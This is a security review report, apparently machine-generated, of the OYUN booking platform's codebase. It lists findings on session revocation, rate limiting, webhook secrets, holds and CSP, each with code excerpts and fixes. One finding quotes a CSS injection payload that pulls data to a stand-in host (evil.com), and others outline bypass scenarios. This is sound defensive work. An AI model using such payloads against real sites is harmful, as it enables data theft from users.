# OYUN Codebase Security & Architecture Review

**Review Date:** 2026-12-03  
**Codebase Size:** LARGE (200+ TypeScript/React files)  
**Strategy:** SURGICAL (critical paths only) per differential-review methodology  
**Scope:** `src/modules/` — web, partner, admin, shared

---

## Executive Summary

**Overall Risk Rating: MEDIUM**

The codebase demonstrates **strong architectural discipline** with:
- Enforced module boundaries (ESLint)
- Single storage gateway pattern
- Comprehensive authorization tests (124 lines)
- Tenant isolation tests (120 lines)
- Payment race condition guards
- V2 slot migration with proper guards

**Critical Findings:** 3 HIGH, 5 MEDIUM, 8 LOW  
**Confidence:** 90% (test coverage for auth/payments/tenant isolation is excellent; some legacy V1 paths untested)

---

## HIGH Risk Findings

### H1: `session.ts` — In-Memory Session Revocation Not Distributed

**File:** `src/modules/shared/backend/session.ts:25-44`  
**Blast Radius:** All partner/admin sessions across all server instances

```typescript
const revokedTokens = new Set<string>();
let adminRevokedBeforeTimestamp = 0;
```

**Attack Scenario:**
1. Admin revokes all sessions via `revokeAllAdminSessions()` (line 33-35)
2. Request lands on **different** serverless instance → revoked set is empty → session accepted
3. Attacker retains access until token naturally expires (8 hours)

**Impact:** Session revocation is **per-instance only**. On Vercel (serverless), each cold start gets fresh memory.

**Fix:** Store revocation in database (Supabase) with `revoked_at` timestamp, check on every `verifySessionToken()`.

---

### H2: `rate-limit.ts` — Fixed-Window In-Memory Rate Limiter Bypassable

**File:** `src/modules/shared/backend/rate-limit.ts:1-32`  
**Blast Radius:** All rate-limited endpoints (booking, holds, login, referrals)

```typescript
const windows = new Map<string, { count: number; resetAt: number }>();
```

**Attack Scenario:**
1. Attacker sends 60 requests at `t=00:59` (window 1)
2. Sends 60 requests at `t=01:01` (window 2)
3. **Total: 120 requests in 2 minutes** despite limit of 60/10min

**Additional Issues:**
- Per-instance only (same serverless problem as H1)
- No distributed coordination
- Sweep interval 60s leaves stale entries

**Fix:** Use Vercel Edge Middleware + KV or Upstash Redis for distributed rate limiting. Keep in-memory as fallback only.

---

### H3: `store.ts` — Dev Fallback to Local File Silently Swallows Supabase Errors

**File:** `src/modules/shared/database/store.ts:569-586`

```typescript
function fallBackInDev(err: unknown): boolean {
  if (process.env.NODE_ENV !== 'development') return false;
  devFallback.__oyunSupabaseFailed = true;
  console.warn(...); // Only warning
  return true;
}
```

**Attack Scenario:**
1. Production misconfiguration (wrong `SUPABASE_SECRET_KEY`)
2. `NODE_ENV=production` but `VERCEL=1` not set (custom deploy)
3. Falls back to local `.data/db.json` — **bookings not shared, double-bookings possible**

**Code Path:** `getDb()` line 609 calls `fallBackInDev()` on any error.

**Fix:** 
- Add explicit `ALLOW_LOCAL_FALLBACK=1` env var required for fallback
- In production, **always throw** on Supabase failure
- Add startup health check that fails deploy if Supabase unreachable

---

## MEDIUM Risk Findings

### M1: `partner-auth.ts` — No Brute-Force Protection on Partner/Staff Login

**File:** `src/modules/shared/backend/partner-auth.ts` (via `session.ts` cookie creation)

**Issue:** `createSession()` (line 75-90) sets cookie without checking failed attempts. Combined with H2 (no distributed rate limit), allows credential stuffing.

**Fix:** Add login attempt tracking per email/IP in database with exponential backoff.

---

### M2: `payments.ts` — Webhook Secret Falls Back to Hardcoded Test Value

**File:** `src/modules/web/backend/payments.ts:98-101`

```typescript
export function razorpayWebhookSecret(): string | undefined {
  if (process.env.RAZORPAY_WEBHOOK_SECRET) return process.env.RAZORPAY_WEBHOOK_SECRET;
  return process.env.NODE_ENV === 'production' ? undefined : 'test_webhook_secret';
}
```

**Risk:** If `NODE_ENV !== 'production'` but deployed (e.g., staging with `NODE_ENV=staging`), uses known secret `'test_webhook_secret'`.

**Fix:** Require `RAZORPAY_WEBHOOK_SECRET` in all non-local environments. Fail closed.

---

### M3: `v2-slots.ts` — `resolveBookable()` Auto-Syncs Venue on Every Call

**File:** `src/modules/shared/database/v2-slots.ts:63-74`

```typescript
if (!venueId) {
  const db = await getDb();  // Loads ENTIRE store
  const turf = db.turfs.find((t) => t.id === turfId);
  if (turf) {
    const { data: syncedId } = await client.rpc('sync_turf_to_venue', { turf_data: turf });
    venueId = syncedId;
  }
}
```

**Risk:** 
- `getDb()` loads full database (all turfs, bookings, players)
- Called on **every slot availability request** (high traffic)
- No caching of sync result
- Race condition: concurrent requests may sync multiple times

**Fix:** 
- Pre-sync venues via migration/admin action
- Cache venue ID in `turfs` table
- Remove auto-sync from hot path

---

### M4: `booking-actions.ts` — Device Holder Used for Holds Without Cryptographic Binding

**File:** `src/modules/web/backend/booking-actions.ts:78, 90, 114, 214`

```typescript
const holder = (await deviceHolder(true))!;  // Creates/gets device ID from cookie
```

**Risk:** Device ID stored in cookie (`device_holder`); attacker copies cookie → steals hold. No rotation, no binding to session.

**Fix:** Bind holds to Clerk user ID when signed in. For anonymous, use short-lived signed JWT in cookie (not raw ID).

---

### M5: `csp.ts` — `unsafe-inline` Styles Allowed in Production

**File:** `src/modules/shared/backend/csp.ts:32`

```typescript
"style-src 'self' 'unsafe-inline' https://fonts.googleapis.com",
```

**Risk:** Inline styles (`<style>` or `style=`) execute. If any XSS injects `<style>@import url(evil.com)</style>`, leaks data via CSS exfiltration.

**Fix:** Move all styles to CSS modules/Next.js `inlineCss: true` (already enabled in `next.config.ts:18`). Remove `'unsafe-inline'` from `style-src`.

---

## LOW Risk Findings

### L1: `errors.ts` — `ValidationError` Has No Structured Data

**File:** `src/modules/shared/backend/errors.ts:1-2`

```typescript
export class ValidationError extends Error {}
```

**Issue:** No error codes, field names, or i18n keys. Frontend must parse message strings.

**Fix:** Add `code`, `field`, `params` properties.

---

### L2: `session.ts` — Token Format Allows Subject with Dots (Line 78 Check)

**File:** `src/modules/shared/backend/session.ts:56-58`

```typescript
const parts = token.split('.');
if (parts.length !== 4) return null;
```

**Issue:** Line 78 rejects subject containing `.` but split on `.` first. Subject `admin.user` → 5 parts → rejected. **But** if subject is `admin` (line 66 allows bare `admin`), token is `admin.admin.123.sig` — 4 parts, valid. Ambiguous.

**Fix:** Use URL-safe base64 encoding for subject, or enforce `subject !== role`.

---

### L3: `store.ts` — `lazyCopy()` Uses `structuredClone()` Which Fails on Some Types

**File:** `src/modules/shared/database/store.ts:283`

```typescript
get() {
  if (!copies.has(key)) copies.set(key, structuredClone((base as Record<string, unknown>)[key]));
  return copies.get(key);
}
```

**Risk:** `structuredClone()` throws on functions, DOM nodes, circular refs. Database types should be plain objects but future changes could break.

**Fix:** Add runtime assertion or use `JSON.parse(JSON.stringify())` with reviver for known types.

---

### L4: `payments.ts` — `autoRefundRaceLostPayment()` Uses In-Memory `processedRefunds` Map

**File:** `src/modules/web/backend/payments.ts:51, 147-149, 216`

```typescript
const processedRefunds = new Map<string, RefundResult>();
```

**Risk:** Serverless restart loses idempotency key → duplicate refunds possible. Database insert (line 195-202) is best-effort (`console.warn` on failure).

**Fix:** Make DB insert the source of truth; check `refunds` table before issuing.

---

### L5: `partner-actions.ts` — Temporary Password Returned in Success Message

**File:** `src/modules/partner/backend/partner-actions.ts:617`

```typescript
return { ok: `${name} can now log in at /partner/login with ${email} and temporary password: ${password}` };
```

**Risk:** Password in server action response → may appear in browser devtools, logs, or be cached.

**Fix:** Send password via separate channel (email/SMS) or require password setup on first login.

---

### L6: `admin-actions.ts` — No Audit Log for Admin Actions

**File:** `src/modules/admin/backend/admin-actions.ts` (e.g., `adjustWallet`, `togglePlayerBan`, `saveSettings`)

**Risk:** Admin can modify wallets, ban users, change platform settings without trace.

**Fix:** Add `audit_log` table; write entry on every admin mutation with admin ID, action, before/after.

---

### L7: `launch-checks.ts` — `realtimeBroadcastWorks()` Only Checks Once Per 5 Min

**File:** `src/modules/shared/backend/realtime.ts:27-36`

```typescript
const OK_TTL_MS = 5 * 60 * 1000;
```

**Risk:** Realtime fails → cached as OK for 5 min → admin dashboard shows green, but slot updates don't propagate.

**Fix:** Reduce TTL to 30s; add explicit "test broadcast" button in admin UI.

---

### L8: `v2-slots.ts` — `v2BlockSlot()` Defaults to 60-Minute Duration

**File:** `src/modules/shared/database/v2-slots.ts:585`

```typescript
export async function v2BlockSlot(..., durationMinutes: number = 60, ...) { ... }
```

**Risk:** Partner UI may call without `durationMinutes` → blocks 1 hour even if slot is 30 min. No validation against bookable `slotMinutes`.

**Fix:** Require explicit duration; validate against bookable config.

---

## Architecture Strengths (Not Findings)

| Area | Assessment |
|------|------------|
| Module Boundaries | **Excellent** — ESLint enforces `web`/`partner`/`admin` isolation |
| Storage Gateway | **Excellent** — Single `store.ts` with Supabase + local, delta sync, optimistic locking |
| Authorization | **Excellent** — `authorization.test.ts` asserts every action checks permissions before data access |
| Tenant Isolation | **Excellent** — `tenant-isolation.test.ts` proves owner A cannot touch owner B's data |
| Payment Race Guards | **Strong** — `claim_payment_event` RPC + `confirm_payment` + auto-refund on race |
| V2 Migration | **Strong** — Feature flag, per-request cache, clear separation, rejects legacy creates |
| Security Headers | **Strong** — CSP, HSTS, COOP, CORP, COEP, Permissions-Policy all configured |
| CI/CD | **Excellent** — Lint (0 warnings), typecheck, unit, E2E, SQL, secret scan, Lighthouse |

---

## Test Coverage Analysis

| Category | Files | Notes |
|----------|-------|-------|
| Unit (Vitest) | 87 | Pure logic only; good coverage for auth, payments, time, pricing |
| Cross-cutting | 27 | Authorization, tenant isolation, payments-v2, holds, check-in, reschedule |
| E2E (Playwright) | Desktop + Mobile | Runs against `next dev` with blanked secrets |
| SQL | `supabase/tests/*.sql` | Runs against Postgres 17 in CI |

**Gaps:**
- No integration tests for `store.ts` mutate/conflict paths
- No load tests for delta sync under concurrent writes
- V1 legacy paths (`booksInV2() === false`) lightly tested
- No chaos testing for Supabase Realtime failures

---

## Recommended Action Plan

### P0 (Do First — Security)
1. **Fix H1:** Move session revocation to database
2. **Fix H2:** Replace in-memory rate limiter with distributed (Upstash/Vercel KV)
3. **Fix H3:** Require explicit opt-in for local fallback; fail closed in production

### P1 (High Impact)
4. **Fix M1:** Add login brute-force protection
5. **Fix M2:** Require webhook secret in all deployed environments
6. **Fix M3:** Remove auto-sync from `resolveBookable()` hot path
7. **Fix M4:** Bind holds to authenticated identity or signed JWT

### P2 (Quality)
8. **Fix M5:** Remove `'unsafe-inline'` from CSP style-src
9. **Fix L4:** Make refund idempotency DB-backed
10. **Fix L6:** Add admin audit logging
11. **Fix L5:** Don't return temp passwords in action responses

### P3 (Tech Debt)
12. **Fix L1:** Structured validation errors
13. **Fix L2:** Unambiguous token format
14. **Fix L3:** Safer cloning in `lazyCopy()`
15. **Fix L7:** Reduce realtime probe TTL
16. **Fix L8:** Require explicit block duration

---

## Appendix: Files Analyzed

| File | Lines | Risk Area |
|------|-------|-----------|
| `src/modules/shared/database/store.ts` | 668 | Data layer, mutations, sync |
| `src/modules/shared/backend/session.ts` | 114 | Auth tokens, revocation |
| `src/modules/shared/backend/partner-auth.ts` | 93 | RBAC, tenant isolation |
| `src/modules/shared/backend/csp.ts` | 44 | Security headers |
| `src/modules/shared/backend/rate-limit.ts` | 32 | Rate limiting |
| `src/modules/web/backend/payments.ts` | 429 | Payment webhooks, race guards |
| `src/modules/web/backend/booking-actions.ts` | 573 | Booking flow, holds, v2 checkout |
| `src/modules/shared/backend/cron-auth.ts` | 19 | Cron security |
| `src/modules/shared/backend/launch-checks.ts` | 109 | Production readiness |
| `src/modules/shared/database/v2-slots.ts` | 628 | V2 slot management |
| `src/modules/web/backend/v2-checkout.ts` | 93 | V2 payment confirmation |
| `src/modules/shared/database/v2-bookings.ts` | 350 | V2 read/write mapping |
| `src/modules/partner/backend/partner-actions.ts` | 800 | Partner dashboard actions |
| `src/modules/admin/backend/admin-actions.ts` | 580 | Admin console actions |

---

*Generated via differential-review methodology (Phases 0-4 + adversarial modeling for HIGH risk)*